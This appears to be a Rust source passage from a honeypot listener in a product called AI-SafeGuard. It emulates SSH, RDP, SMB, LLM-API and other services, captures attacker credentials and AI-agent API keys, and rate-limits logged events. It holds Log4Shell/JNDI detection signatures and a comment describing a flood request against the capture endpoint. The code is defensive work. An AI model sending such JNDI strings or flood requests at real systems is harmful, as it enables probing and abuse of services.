//! 监听器：bind / accept / 停机 + 会话分派与两级并发预算。
//!
//! 并发模型（0.5.9 H102）：全局信号量兜底所有蜜罐连接；交互会话（假 Shell 等
//! 有状态多轮）额外受独立小额预算约束——长会话不得挤占全局额度饿死其他监听器。
//! 满额一律静默丢连接（全局）或优雅拒绝并留事件（交互），蜜罐自身不能被打挂。

use aisafeguard_core::config::{FingerprintConfig, HoneypotConfig, ListenerConfig};
use aisafeguard_core::event::{EventBus, SecurityEvent};
use aisafeguard_core::net::bind_tcp_listener_retried;
use aisafeguard_core::now_ts;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

use tokio::net::TcpStream;
use tokio::sync::{Semaphore, watch};

use crate::canary::CanaryState;
use crate::shell::ShellRuntime;
use crate::templates::TemplateRegistry;
use crate::{
    SessionOutcome, docker, elasticsearch, http, llmapi, mcp, mysql, protocol, rdp, redis, smb,
};

/// 每连接会话共享的运行时（0.5.11 收敛：假 Shell/蜜饵/模板/反识别参数/凭证
/// 采集开关统一入口，协议分派按 kind 取用）。
pub(crate) struct SessionCtx {
    pub shell: Option<Arc<ShellRuntime>>,
    pub canary: Option<Arc<CanaryState>>,
    /// 模板注册表（H300；None = 未启用）
    pub templates: Option<Arc<TemplateRegistry>>,
    /// 反识别参数（H320）：banner/版本固定于启动，会话语义不热变
    pub fp: FingerprintConfig,
    /// [honeypot.shell].hostname：fingerprint 中空串身份字段（smb/rdp）的回退源
    pub shell_hostname: String,
    pub collect_creds: bool,
    /// [honeypot.ai_agent]：AI 诱饵与采集端点的唯一总闸。诱饵由 http/mcp 监听器
    /// 下发，采集端点也必须在**同一个**监听器上应答，两者共用这份配置。
    pub ai_agent: aisafeguard_core::config::AiAgentConfig,
}

const MAX_CONCURRENT: usize = 64;
/// 交互会话独立预算（0.5.9 跨任务红线）：默认 8，防止长会话刷满全局 64 额度。
const MAX_INTERACTIVE: usize = 8;

#[derive(Debug, Clone)]
pub struct ListenerState {
    pub name: String,
    pub port: u16,
    pub kind: String,
    /// 交互模式：「低交互」banner 级 /「中交互」假 Shell（0.5.10 H150 能力可见）
    pub mode: String,
    /// 实际运行状态：bind 成功 = true，停机/绑定失败 = false。
    /// 配置里有 ≠ 真的在跑——GUI 状态章以这个为准（0.5.12）。
    pub running: Arc<AtomicBool>,
}

/// kind + 假 Shell 运行时可用性 → 交互模式（与 is_interactive_session 同一口径）
fn interaction_mode(kind: &str, shell: Option<&ShellRuntime>) -> &'static str {
    if is_interactive_session(kind, shell) {
        "中交互"
    } else {
        "低交互"
    }
}

/// 运行时监听器注册表行：一个配置行对应一条，含热启停控制通道。
struct RuntimeListener {
    cfg: ListenerConfig,
    /// 交互模式（启动时按 shell 运行时可用性算好；热启沿用）
    mode: String,
    running: Arc<AtomicBool>,
    /// 服务任务是否存活（bind 失败会退出任务；热启动据此决定唤醒还是重拉）
    task_alive: Arc<AtomicBool>,
    /// 期望状态镜像（原子可读）：false → 摘下监听驻留；true → 服务
    desired_state: Arc<AtomicBool>,
    /// 期望状态的广播通道（镜像变更时发送）
    desired_tx: watch::Sender<bool>,
}

pub struct HoneypotHandle {
    /// 运行时注册表（配置行 + 模板监听器都在；停机/热停的行保留以便热启动）
    registry: Mutex<Vec<RuntimeListener>>,
    /// 共享会话上下文：热启动新任务时复用（shell 运行时/蜜饵/模板/指纹）
    ctx: Arc<SessionCtx>,
    bus: EventBus,
    shutdown: watch::Sender<bool>,
}

impl HoneypotHandle {
    /// 全局停机（进程退出用）：所有监听器优雅退出。
    pub fn stop(&self) {
        let _ = self.shutdown.send(true);
    }

    /// 状态快照（status/API 用）：全部注册行，含未运行行。
    pub fn listeners(&self) -> Vec<ListenerState> {
        self.registry
            .lock()
            .map(|reg| {
                reg.iter()
                    .map(|r| ListenerState {
                        name: r.cfg.name.clone(),
                        port: r.cfg.port,
                        kind: r.cfg.kind.clone(),
                        mode: r.mode.clone(),
                        running: Arc::clone(&r.running),
                    })
                    .collect()
            })
            .unwrap_or_default()
    }

    /// 热停止：期望状态收敛为 false，服务任务摘下监听并释放端口后驻留等待。
    /// 非阻塞（发信号即返回）；状态以 `listeners()` 快照为准，GUI 缓存 2s 内刷新。
    /// 幂等：已停止的行直接返回 Ok。
    pub fn stop_listener(&self, name: &str) -> Result<(), String> {
        let (desired_state, desired_tx) = {
            let reg = self
                .registry
                .lock()
                .map_err(|_| "注册表锁中毒".to_string())?;
            reg.iter()
                .find(|r| r.cfg.name == name)
                .map(|r| (r.desired_state.clone(), r.desired_tx.clone()))
                .ok_or_else(|| format!("监听器 [{name}] 不在运行时注册表中"))?
        };
        desired_state.store(false, Ordering::Relaxed);
        let _ = desired_tx.send(false);
        Ok(())
    }

    /// 热启动：期望状态收敛为 true。任务存活（含停止指令在途）→ 唤醒/撤回停止，
    /// 任务由同一生命周期重新 bind（无端口竞态窗口）；任务已死（bind 失败/全局
    /// 停机）→ 重拉。非阻塞；bind 失败留 engine 错误事件，状态以 `listeners()` 为准。
    pub fn start_listener(&self, name: &str) -> Result<(), String> {
        let (cfg, running, task_alive, desired_state, desired_tx, shutdown_rx) = {
            let reg = self
                .registry
                .lock()
                .map_err(|_| "注册表锁中毒".to_string())?;
            let r = reg
                .iter()
                .find(|r| r.cfg.name == name)
                .ok_or_else(|| format!("监听器 [{name}] 不在运行时注册表中"))?;
            if r.running.load(Ordering::Relaxed) && r.desired_state.load(Ordering::Relaxed) {
                return Err(format!("监听器 [{name}] 已在运行"));
            }
            // 总闸关闭时热启 `kind=llmapi` 面同样被拒（等价 disabled，不建对外仿真面）
            if !listener_gate_open(&r.cfg.kind, &self.ctx.ai_agent) {
                return Err(format!(
                    "监听器 [{name}] 需要 [honeypot.ai_agent].enabled=true 才能启动"
                ));
            }
            (
                r.cfg.clone(),
                Arc::clone(&r.running),
                Arc::clone(&r.task_alive),
                r.desired_state.clone(),
                r.desired_tx.clone(),
                self.shutdown.subscribe(),
            )
        };
        desired_state.store(true, Ordering::Relaxed);
        let _ = desired_tx.send(true);
        if task_alive.load(Ordering::Relaxed) {
            return Ok(()); // 驻留任务会唤醒/撤回停止并重新 bind
        }
        // 任务已死（bind 失败/全局停机后）：重拉一个服务任务
        let desired_rx = desired_tx.subscribe();
        let bus = self.bus.clone();
        let ctx = Arc::clone(&self.ctx);
        tokio::spawn(spawn_guarded_listener(
            cfg,
            bus,
            shutdown_rx,
            ctx,
            running,
            task_alive,
            desired_rx,
        ));
        Ok(())
    }
}

/// 必须在 tokio runtime 上下文中调用。data_dir 用于假 Shell host key 的
/// 默认落盘位置（<data_dir>/honeypot/，fed 证书路径同款约定）。
pub fn start(cfg: &HoneypotConfig, bus: EventBus, data_dir: &std::path::Path) -> HoneypotHandle {
    let (shutdown_tx, shutdown_rx) = watch::channel(false);
    let collect_creds = cfg.credentials.enabled;
    // 会话上下文始终构建（热启动 start_listener 复用）；假 Shell 运行时仅在
    // 蜜罐启用且 shell.enabled 时装配——host key 落盘是副作用，禁用时不产生
    let canary = if cfg.enabled && cfg.canary.enabled {
        match crate::canary::CanaryState::resolve(&cfg.canary.key, data_dir) {
            Ok(v) => {
                let v = Arc::new(v);
                if !cfg.canary.fs_paths.is_empty() {
                    let placed =
                        crate::canary::place_and_watch_fs_canaries(&cfg.canary.fs_paths, &bus, &v);
                    if placed > 0 {
                        bus.publish(SecurityEvent::engine(
                            "info",
                            format!("文件系统蜜饵已启用: {placed} 处（读取即告警）"),
                        ));
                    }
                }
                Some(v)
            }
            Err(e) => {
                bus.publish(SecurityEvent::engine(
                    "error",
                    format!("蜜饵密钥初始化失败,HTTP 蜜饵停用: {e}"),
                ));
                None
            }
        }
    } else {
        None
    };
    let shell = if cfg.enabled && cfg.shell.enabled {
        match crate::shell::start_runtime(&cfg.shell, data_dir) {
            Ok(rt) => {
                bus.publish(SecurityEvent::engine(
                    "info",
                    format!(
                        "假 Shell 已启用（ssh 升级中交互,用户 {}@{}）",
                        cfg.shell.username, cfg.shell.hostname
                    ),
                ));
                Some(rt)
            }
            Err(e) => {
                bus.publish(SecurityEvent::engine(
                    "error",
                    format!("假 Shell host key 初始化失败,ssh 保持 banner 低交互: {e}"),
                ));
                None
            }
        }
    } else {
        None
    };
    // 模板（0.5.11 H300）：默认关。加载注册表并把模板监听器追加到运行列表；
    // 内容变更走轮询热重载，增删模板目录需重启（轮询只告警提示）
    let mut extra_listeners: Vec<ListenerConfig> = Vec::new();
    let templates: Option<Arc<TemplateRegistry>> = if cfg.enabled && cfg.templates.enabled {
        let root = if cfg.templates.dir.is_empty() {
            data_dir.join("honeypot").join("templates")
        } else {
            std::path::PathBuf::from(&cfg.templates.dir)
        };
        let occupied: Vec<u16> = cfg
            .listeners
            .iter()
            .filter(|l| l.enabled)
            .map(|l| l.port)
            .collect();
        let (registry, extra) = TemplateRegistry::load(&root, &occupied, &bus);
        extra_listeners = extra;
        crate::templates::spawn_template_poller(registry.clone(), bus.clone());
        Some(registry)
    } else {
        None
    };
    let ctx = Arc::new(SessionCtx {
        shell,
        canary,
        templates,
        fp: cfg.fingerprint.clone(),
        shell_hostname: cfg.shell.hostname.clone(),
        collect_creds,
        ai_agent: cfg.ai_agent.clone(),
    });
    // 运行时注册表：配置行 + 模板监听器全部登记（disabled 行 running=false，
    // 可热启动）；enabled 行立即拉起。
    //
    // plan-ai-agent §5.2「新能力默认关」：`kind=llmapi` 的仿真面只在
    // `[honeypot.ai_agent].enabled=true` 时才 bind——否则升级后凭配置里的旧行
    // 就会凭空多出一个对外的模型网关仿真面（这里按「等价 disabled」处理）。
    let mut registry: Vec<RuntimeListener> = Vec::new();
    for l in cfg.listeners.iter().chain(extra_listeners.iter()) {
        let active = l.enabled && listener_gate_open(&l.kind, &ctx.ai_agent);
        let (desired_tx, _) = watch::channel(active);
        let running = Arc::new(AtomicBool::new(false));
        let task_alive = Arc::new(AtomicBool::new(false));
        if active {
            let desired_rx = desired_tx.subscribe();
            tokio::spawn(spawn_guarded_listener(
                l.clone(),
                bus.clone(),
                shutdown_rx.clone(),
                ctx.clone(),
                running.clone(),
                task_alive.clone(),
                desired_rx,
            ));
        }
        let desired_state = Arc::new(AtomicBool::new(active));
        registry.push(RuntimeListener {
            cfg: l.clone(),
            mode: if active {
                interaction_mode(&l.kind, ctx.shell.as_deref()).to_string()
            } else {
                "未启用".to_string()
            },
            running,
            task_alive,
            desired_state,
            desired_tx,
        });
    }
    if !cfg.enabled {
        bus.publish(SecurityEvent::engine("info", "蜜罐功能已禁用"));
    }
    HoneypotHandle {
        registry: Mutex::new(registry),
        ctx,
        bus,
        shutdown: shutdown_tx,
    }
}

/// 服务任务包装：管理 task_alive 生命周期标志——任务退出（bind 失败/全局停机）
/// 后置 false，热启动据此决定唤醒驻留任务还是重拉新任务。
async fn spawn_guarded_listener(
    l: ListenerConfig,
    bus: EventBus,
    shutdown: watch::Receiver<bool>,
    ctx: Arc<SessionCtx>,
    running: Arc<AtomicBool>,
    task_alive: Arc<AtomicBool>,
    desired: watch::Receiver<bool>,
) {
    task_alive.store(true, Ordering::Relaxed);
    run_listener(l, bus, shutdown, ctx, running.clone(), desired).await;
    // 单一出口统一清标志：run_listener 的所有 return 路径（含全局停机）
    // 都必须落成「未运行」，否则状态章会残留僵尸的「运行中」
    running.store(false, Ordering::Relaxed);
    task_alive.store(false, Ordering::Relaxed);
}

/// 服务任务主体：期望状态驱动的服务循环（0.5.12 热启停）。
///
/// desired=true → bind 并服务；翻 false → 摘下监听（释放端口）后**驻留等待**
/// （不杀任务：热停→热启由同一任务重绑，无端口竞态窗口）；bind 失败 → AddrInUse
/// 分段长窗重试（快 3×500ms + 慢 5s 至总窗 ~120s，core::net 统一；2026-12-02
/// VPS 3389 两次事故——TIME_WAIT 与孤儿态连接，机理见 core::net 模块头），
/// 总窗耗尽仍失败则留错误事件后退出任务（热启动重拉重试，不做死循环重试）。
/// 全局 shutdown 任何状态立即退出——但 bind 重试循环不轮询 shutdown，重试期间
/// 信号最多滞后 ~120s：stop() 不 join 任务、drop runtime 即收尾，且重试期间
/// 不占端口与并发预算，无实际影响。
/// 每源连接事件限流（审计 run-1 D2）：连接 flood 把每个 accept 都灌成一条
/// 落库事件（含零字节端口探测会话），无上限即拿磁盘当攻击面。同源每分钟
/// 最多 CONN_EVENT_RATE 条常规事件；会话仿真与应答不受影响。
const CONN_EVENT_RATE: u32 = 30;

/// 每源每分钟允许落库的「带 `llm_hint` 的命中」条数（二级上限，审查 HIGH）。
///
/// 一级限流对带 `llm_hint` 的命中整体豁免（否则「交 key 那一步」会被 30 条/分钟
/// 掐掉，只剩一条 critical 定罪、结构化捕获全丢）。但 `is_agent_signal` 只要
/// `model` 成立就算数，所以 `GET /__agent_report?m=x` 每连接都能豁免——单 IP 即可
/// 无限灌库（`event_retention_days` 默认 365）并刷爆 critical/high 告警。
/// 这里补二级上限：超限丢弃，但**首次出现的新 `key_sha256` 永远放行**（真 key 不丢）。
const CAPTURE_EVENT_RATE: u32 = 60;

/// 二级限流的判定结果。
enum CaptureGate {
    /// 放行。`dropped` > 0 = 此前已丢弃这么多条，需在下一条放行事件的摘要里留痕。
    Allow { dropped: u32 },
    /// 丢弃本条（超限且不是首次出现的新 key）。
    Drop,
}

#[derive(Default)]
struct EventGate {
    /// (分钟桶, 桶内已用数)
    buckets: std::collections::HashMap<std::net::IpAddr, (i64, u32)>,
    /// 二级上限：(分钟桶, 桶内已放行数, 本桶已丢弃数)
    capture: std::collections::HashMap<std::net::IpAddr, (i64, u32, u32)>,
    /// 已放行过的 `key_sha256`（跨源全局去重）：同一把 key 换个源再来不算「新 key」，
    /// 否则换端口/换机器就能继续绕开上限。表有界——多源 flood 时粗暴清空，
    /// 只影响「首次」判定的精度，不影响上限本身。
    seen_keys: std::collections::HashSet<String>,
}

impl EventGate {
    fn allow(&mut self, ip: std::net::IpAddr) -> bool {
        if self.buckets.len() > 10_000 {
            // 多源 flood 时表自身也有界：粗暴清桶，只影响计数精度
            self.buckets.clear();
        }
        let now_min = now_ts() / 60;
        let slot = self.buckets.entry(ip).or_insert((now_min, 0));
        if slot.0 != now_min {
            *slot = (now_min, 0);
        }
        if slot.1 >= CONN_EVENT_RATE {
            return false;
        }
        slot.1 += 1;
        true
    }

    /// 带 `llm_hint` 的命中的二级限流（见 [`CAPTURE_EVENT_RATE`]）。
    ///
    /// 放行规则（按顺序）：
    /// 1. `key_sha256` 是**首次出现**的 → 无条件放行（并登记进 `seen_keys`）；
    /// 2. 否则本分钟桶未满 `CAPTURE_EVENT_RATE` → 放行；
    /// 3. 否则丢弃，并把该源本桶的丢弃计数 +1（下次放行时带出痕迹）。
    fn allow_capture(&mut self, ip: std::net::IpAddr, key_sha: Option<&str>) -> CaptureGate {
        if self.capture.len() > 10_000 {
            self.capture.clear();
        }
        if self.seen_keys.len() > 10_000 {
            self.seen_keys.clear();
        }
        // 先判「新 key」（借用 seen_keys），再借用 capture——两个字段互不干扰
        let fresh_key = match key_sha.map(str::trim) {
            Some(k) if !k.is_empty() => self.seen_keys.insert(k.to_string()),
            _ => false,
        };
        let now_min = now_ts() / 60;
        let slot = self.capture.entry(ip).or_insert((now_min, 0, 0));
        if slot.0 != now_min {
            *slot = (now_min, 0, 0);
        }
        if fresh_key || slot.1 < CAPTURE_EVENT_RATE {
            slot.1 += 1;
            let dropped = std::mem::take(&mut slot.2);
            return CaptureGate::Allow { dropped };
        }
        slot.2 = slot.2.saturating_add(1);
        CaptureGate::Drop
    }
}

async fn run_listener(
    l: ListenerConfig,
    bus: EventBus,
    mut shutdown: watch::Receiver<bool>,
    ctx: Arc<SessionCtx>,
    running: Arc<AtomicBool>,
    mut desired: watch::Receiver<bool>,
) {
    // F806 双栈监听：显式 IPV6_V6ONLY=false 的 [::] 套接字同时收 v6 与 v4-mapped
    // （Windows 默认 v6only=1，必须显式关，否则 v4 蜜罐面消失）；无 v6 栈/被禁用
    // → 回退 0.0.0.0 纯 v4。v4-mapped 对端地址在 handle_conn 入口归一化为 v4。
    let addr_dual = std::net::SocketAddr::new(std::net::Ipv6Addr::UNSPECIFIED.into(), l.port);
    let addr_v4 = std::net::SocketAddr::new(std::net::Ipv4Addr::UNSPECIFIED.into(), l.port);
    loop {
        // 期望状态闸门：false → 摘下监听驻留（不占端口、不占并发预算）
        while !*desired.borrow_and_update() {
            running.store(false, Ordering::Relaxed);
            tokio::select! {
                _ = shutdown.changed() => return,
                changed = desired.changed() => {
                    if changed.is_err() {
                        return; // 期望状态通道关闭：注册表已亡，随引擎退场
                    }
                }
            }
        }
        // 先试双栈（显式 v6only=false；Windows 默认 v6only=1 必须显式关，否则
        // v4 蜜罐面消失）；无 v6 栈/被禁用 → 回退纯 v4。SO_REUSEADDR（Unix 下
        // 解 TIME_WAIT 重启竞态）与 AddrInUse 分段长窗重试统一在 core::net 做
        // （2026-12-02 VPS 3389 两次事故）
        let bind_ctx = format!("蜜罐 [{}]", l.name);
        let listener = match bind_tcp_listener_retried(addr_dual, Some(false), &bind_ctx).await {
            Ok(v) => v,
            Err(e) if e.kind() == std::io::ErrorKind::AddrInUse => {
                // 总窗 ~120s 耗尽仍 AddrInUse：端口确被其他进程占用（TIME_WAIT
                // 已被 SO_REUSEADDR 解、孤儿态已在窗口内排空，不再误报），保留原提示语义
                running.store(false, Ordering::Relaxed);
                bus.publish(SecurityEvent::engine(
                    "error",
                    format!(
                        "蜜罐 [{}] 绑定 :{} 失败：端口已被占用——很可能另一个 AI-SafeGuard 实例正在运行（单机只应运行一个实例），结束另一实例后热启动或重启本程序",
                        l.name, l.port
                    ),
                ));
                return; // 退出任务：热启动会重拉重试
            }
            // 复合最坏：双栈非 AddrInUse 失败后回退 v4，若 v4 又撞 AddrInUse，
            // v4 自带独立 ~120s 窗（两段相加最坏 ~240s）——真实冲突下这是正确
            // 行为（窗口在等排空），仅在此备注复合效应（审查 2026-12-02）
            Err(_) => match bind_tcp_listener_retried(addr_v4, None, &bind_ctx).await {
                Ok(v) => {
                    tracing::info!("蜜罐 [{}] 双栈绑定不可用，回退纯 IPv4 监听", l.name);
                    v
                }
                Err(e) if e.raw_os_error() == Some(10013) => {
                    // Windows 专属：端口落在系统动态保留段（Hyper-V/winnat 随机圈走，
                    // netsh interface ipv4 show excludedportrange 可查且重启后可能变化）
                    running.store(false, Ordering::Relaxed);
                    bus.publish(SecurityEvent::engine(
                        "error",
                        format!(
                            "蜜罐 [{}] 绑定 :{} 失败：端口落在 Windows 系统保留段（os error 10013）——换端口，或以管理员执行 netsh int ipv4 add excludedportrange 把该端口固定保留",
                            l.name, l.port
                        ),
                    ));
                    return;
                }
                Err(e) => {
                    running.store(false, Ordering::Relaxed);
                    bus.publish(SecurityEvent::engine(
                        "error",
                        format!("蜜罐 [{}] 绑定 :{} 失败: {e}", l.name, l.port),
                    ));
                    return; // 退出任务：热启动会重拉重试
                }
            },
        };
        running.store(true, Ordering::Relaxed);
        bus.publish(SecurityEvent::engine(
            "info",
            format!("蜜罐 [{}] ({}) 已监听 :{}", l.name, l.kind, l.port),
        ));
        let sem = Arc::new(Semaphore::new(MAX_CONCURRENT));
        let interactive_sem = Arc::new(Semaphore::new(MAX_INTERACTIVE));
        let event_gate = Arc::new(Mutex::new(EventGate::default()));
        loop {
            let stream = tokio::select! {
                _ = shutdown.changed() => return,
                // 热停（0.5.12）：期望状态翻 false → 摘下监听回到外层驻留
                _ = desired.changed() => {
                    if !*desired.borrow_and_update() {
                        break;
                    }
                    continue;
                }
                accepted = listener.accept() => match accepted {
                    Ok((s, _)) => s,
                    Err(_) => continue,
                },
            };
            // 满载直接丢弃连接：蜜罐自身不能被打挂
            let Ok(permit) = sem.clone().try_acquire_owned() else {
                drop(stream);
                continue;
            };
            // 交互会话占独立小额预算：满额优雅拒绝并留痕（对齐 OpenSSH 正常拒连语义）
            let interactive_permit = if is_interactive_session(&l.kind, ctx.shell.as_deref()) {
                match interactive_sem.clone().try_acquire_owned() {
                    Ok(p) => Some(p),
                    Err(_) => {
                        // 拒绝留痕同受每源限流（审计 run-1 D2：拒绝事件 flood 同样灌库）
                        let allow = stream
                            .peer_addr()
                            .ok()
                            .map(|a| event_gate.lock().unwrap().allow(a.ip()))
                            .unwrap_or(true);
                        if allow {
                            bus.publish(SecurityEvent::engine(
                                "info",
                                format!(
                                    "蜜罐 [{}] 交互会话并发已满（{}），拒绝新会话",
                                    l.name, MAX_INTERACTIVE
                                ),
                            ));
                        }
                        drop(stream);
                        drop(permit);
                        continue;
                    }
                }
            } else {
                None
            };
            let bus = bus.clone();
            let name = l.name.clone();
            let kind = l.kind.clone();
            let ctx = ctx.clone();
            let event_gate = event_gate.clone();
            tokio::spawn(async move {
                handle_conn(stream, name, kind, bus, ctx, event_gate).await;
                drop(interactive_permit);
                drop(permit);
            });
        }
        running.store(false, Ordering::Relaxed);
        bus.publish(SecurityEvent::engine(
            "info",
            format!("蜜罐 [{}] 已停止", l.name),
        ));
        // 回到外层：desired=false → 驻留；期间又被翻 true → 立即重 bind
    }
}

/// `kind=llmapi` 面是否允许 bind（plan-ai-agent §5.2 新能力默认关）。
/// 其余 kind 恒 true：总闸只约束 AI Agent 仿真面。
fn listener_gate_open(kind: &str, ai: &aisafeguard_core::config::AiAgentConfig) -> bool {
    kind != "llmapi" || ai.enabled
}

/// 该 kind 是否交互会话（有状态多轮）：ssh 由 [honeypot.shell].enabled +
/// host key 可用性决定（H104），telnet 由 shell.telnet_enabled 决定（H120）。
fn is_interactive_session(kind: &str, shell: Option<&ShellRuntime>) -> bool {
    match (kind, shell) {
        ("ssh", Some(rt)) => rt.ssh_config.is_some(),
        ("telnet", Some(rt)) => rt.telnet_enabled,
        _ => false,
    }
}

/// 跨协议载荷签名（F794b① Log4Pot 思路）：全域扫 Log4Shell/JNDI 探测。
/// 所有协议的载荷统一过一遍（攻击者不会只在 HTTP 里打 jndi），命中即定罪。
/// 返回命中点附近的清洗片段（证据串用），无命中 None。
fn jndi_signature_hit(payload: &str) -> Option<String> {
    const SIGS: [&str; 3] = ["${jndi:", "${lower:jndi", "${upper:jndi"];
    let cleaned = crate::sanitize(payload.as_bytes(), crate::MAX_PAYLOAD);
    let lower = cleaned.to_ascii_lowercase();
    for sig in SIGS {
        if let Some(pos) = lower.find(sig) {
            let start = pos.saturating_sub(40);
            let end = (pos + 80).min(cleaned.len());
            let (start, end) = (
                cleaned.floor_char_boundary(start),
                cleaned.ceil_char_boundary(end),
            );
            return Some(cleaned[start..end].to_string());
        }
    }
    None
}

async fn handle_conn(
    mut stream: TcpStream,
    listener: String,
    kind: String,
    bus: EventBus,
    ctx: Arc<SessionCtx>,
    gate: Arc<Mutex<EventGate>>,
) {
    let (remote_ip, remote_port) = match stream.peer_addr() {
        Ok(a) => {
            // F806：双栈监听下 v4 对端呈 ::ffff:x.y.z.w 形态——归一化回 v4，
            // 否则事件/封禁/阶梯的整个管线都会被 v4-mapped 字符串污染
            let ip = match a {
                std::net::SocketAddr::V6(v6) => match v6.ip().to_ipv4_mapped() {
                    Some(v4) => std::net::IpAddr::V4(v4),
                    None => std::net::IpAddr::V6(*v6.ip()),
                },
                std::net::SocketAddr::V4(v4) => std::net::IpAddr::V4(*v4.ip()),
            };
            (ip.to_string(), a.port())
        }
        Err(_) => ("unknown".into(), 0),
    };
    // 每源连接事件限流（审计 run-1 D2）：超限连接的会话仿真与应答不受影响，
    // 只丢弃常规落库事件（ghost/jndi 定罪与 HoneypotHit）；正式凭证记录
    // （CredentialObserved）不在此列——高价值证据不因限流丢失。
    let allow_events = remote_ip
        .parse::<std::net::IpAddr>()
        .map(|ip| gate.lock().unwrap().allow(ip))
        .unwrap_or(true);
    let local_port = stream.local_addr().map(|a| a.port()).unwrap_or(0);

    // ssh/telnet 假 Shell 启用时流被仿真层消费（提前取端口）;其余按 &mut 读一包。
    // banner 解析顺序（H300/H320）：模板覆盖 > [honeypot.fingerprint] 全局默认
    let mut ghost: Option<crate::GhostVerdict> = None;
    let result: std::io::Result<SessionOutcome> = match kind.as_str() {
        "ssh" if ctx.shell.as_ref().is_some_and(|rt| rt.ssh_config.is_some()) => {
            let rt = ctx.shell.clone().expect("守卫已判 Some");
            Ok(crate::shell::ssh_shell_session(stream, rt, ctx.canary.as_deref()).await)
        }
        "telnet" if ctx.shell.as_ref().is_some_and(|rt| rt.telnet_enabled) => {
            let rt = ctx.shell.clone().expect("守卫已判 Some");
            Ok(crate::shell::telnet_shell_session(stream, rt, ctx.canary.as_deref()).await)
        }
        "ssh" => {
            let banner = ctx
                .templates
                .as_ref()
                .and_then(|t| t.banner(&listener))
                .unwrap_or_else(|| ctx.fp.ssh_banner.clone());
            protocol::ssh_session(&mut stream, &banner).await
        }
        "http" => {
            let tpl = ctx.templates.as_ref().and_then(|t| t.http_tpl(&listener));
            http::http_session(
                &mut stream,
                ctx.canary.as_deref(),
                // AI Agent 诱饵/采集总闸：诱饵从本监听器下发，采集端点与仿真网关
                // 也必须在同一个监听器上应答，两端共用同一份配置
                &ctx.ai_agent,
                tpl.as_ref(),
                &ctx.fp.http_server,
                &ctx.fp,
                &ctx.shell_hostname,
            )
            .await
        }
        // F791：MCP 蜜罐（JSON-RPC / Streamable HTTP + 旧 SSE 传输）
        "mcp" => {
            match mcp::mcp_session(
                &mut stream,
                ctx.canary.as_deref(),
                &ctx.fp,
                &ctx.shell_hostname,
                &ctx.ai_agent,
            )
            .await
            {
                Ok((outcome, g)) => {
                    ghost = g;
                    Ok(outcome)
                }
                Err(e) => Err(e),
            }
        }
        // F794a：Docker Engine API 蜜罐（假 daemon + 容器创建 TTP 定罪）
        // /info 的 Name 跟随 shell.hostname（闭包捕获，避免为 ES 也扩签名）
        "docker" => {
            let hostname = ctx.shell_hostname.as_str();
            match http::http_json_session(
                &mut stream,
                ctx.canary.as_deref(),
                &ctx.fp,
                "Docker",
                |m, p, b, c, fp| docker::route(m, p, b, c, fp, hostname),
            )
            .await
            {
                Ok((outcome, g)) => {
                    ghost = g;
                    Ok(outcome)
                }
                Err(e) => Err(e),
            }
        }
        // F794a：Elasticsearch 蜜罐（canary 集群形态 + 写入/脚本注入定罪）
        "elasticsearch" => match http::http_json_session(
            &mut stream,
            ctx.canary.as_deref(),
            &ctx.fp,
            "ES",
            elasticsearch::route,
        )
        .await
        {
            Ok((outcome, g)) => {
                ghost = g;
                Ok(outcome)
            }
            Err(e) => Err(e),
        },
        // plan-ai-agent T1：AI Agent 诱饵 LLM 网关（仿真 OpenAI/Anthropic/Ollama/
        // Azure/LiteLLM + 配置采集端点）。总闸 [honeypot.ai_agent].enabled 在 bind
        // 层已判定，走到这里就说明该仿真面是被显式开启的。
        "llmapi" => {
            match llmapi::llmapi_session(&mut stream, ctx.canary.as_deref(), &ctx.ai_agent).await {
                Ok((outcome, g)) => {
                    ghost = g;
                    Ok(outcome)
                }
                Err(e) => Err(e),
            }
        }
        // F794a+F799：RDP（X.224 协商 + mstshash 自报 + NLA/CredSSP 凭证捕获——
        // TLS accept 要拿走流所有权，传值）
        "rdp" => rdp::rdp_session(stream, &ctx.fp, &ctx.shell_hostname).await,
        // F794a：SMB2（NTLMSSP 挑战 + user/domain/ws 捕获 + 拒绝）
        "smb" => smb::smb_session(&mut stream, &ctx.fp, &ctx.shell_hostname).await,
        "telnet" => protocol::telnet_session(&mut stream, &ctx.fp.telnet_greeting).await,
        "mysql" => mysql::mysql_session(&mut stream, &ctx.fp.mysql_version).await,
        "redis" => redis::redis_session(&mut stream).await,
        _ => protocol::generic_session(&mut stream).await,
    };

    let outcome = match result {
        Ok(v) => v,
        Err(e) => {
            // 读超时属于常态（端口扫描只 connect 不发数据），不按错误处理
            let summary = if e.kind() == std::io::ErrorKind::WouldBlock
                || e.kind() == std::io::ErrorKind::TimedOut
                || e.kind() == std::io::ErrorKind::UnexpectedEof
            {
                "连接建立后未发送数据（疑似端口扫描）".to_string()
            } else {
                format!("会话异常: {e}")
            };
            SessionOutcome {
                summary,
                payload: String::new(),
                http_hint: None,
                interaction: None,
                credentials: Vec::new(),
                // 会话异常/端口扫描：没有任何协议层证据，恒 None
                llm_hint: None,
            }
        }
    };

    // 捕获二级限流（审查 HIGH）：带 `llm_hint` 的命中豁免一级限流，必须有二级上限，
    // 否则单 IP 用 `GET /__agent_report?m=x` 就能无限灌库 + 刷爆 high/critical 告警。
    // 超限时**仍放行首次出现的新 key_sha256**（真正的凭据捕获不因限流丢失），
    // 其余整条丢弃（含本可发出的定罪），并在下一条放行事件的摘要里带出丢弃条数。
    let mut capture_note: Option<String> = None;
    if let Some(hint) = outcome.llm_hint.as_ref() {
        let decision = remote_ip.parse::<std::net::IpAddr>().ok().map(|ip| {
            gate.lock()
                .unwrap()
                .allow_capture(ip, hint.key_sha256.as_deref())
        });
        match decision {
            Some(CaptureGate::Allow { dropped }) => {
                if dropped > 0 {
                    capture_note = Some(format!("[捕获限流: 已丢弃 {dropped} 条]"));
                }
            }
            Some(CaptureGate::Drop) => return,
            // 取不到源 IP（peer_addr 失败）：无源可限，放行（与 allow_events 同口径）
            None => {}
        }
    }

    // F792a②：幽灵工具定罪 → Detection 事件（零误报证据：调假服务器的已知诱饵
    // 工具即攻击）。进快路径证据面——auto_apply 证据门控的「快路径已定罪」层。
    // 先记下 kind：下面 AI 采集侧定罪要判断「同 kind 是否已发过」，避免重复落两条。
    let ghost_kind = ghost.as_ref().map(|g| g.kind.clone());
    if let Some(g) = ghost {
        bus.publish(SecurityEvent::Detection {
            ts: now_ts(),
            kind: g.kind,
            src_ip: remote_ip.clone(),
            confidence: "high".into(),
            severity: g.threat,
            evidence: g.evidence,
            rule_id: None,
            http_hint: outcome.http_hint.clone(),
            tls_fingerprint: None,
            tls_ja4: None,
        });
    }

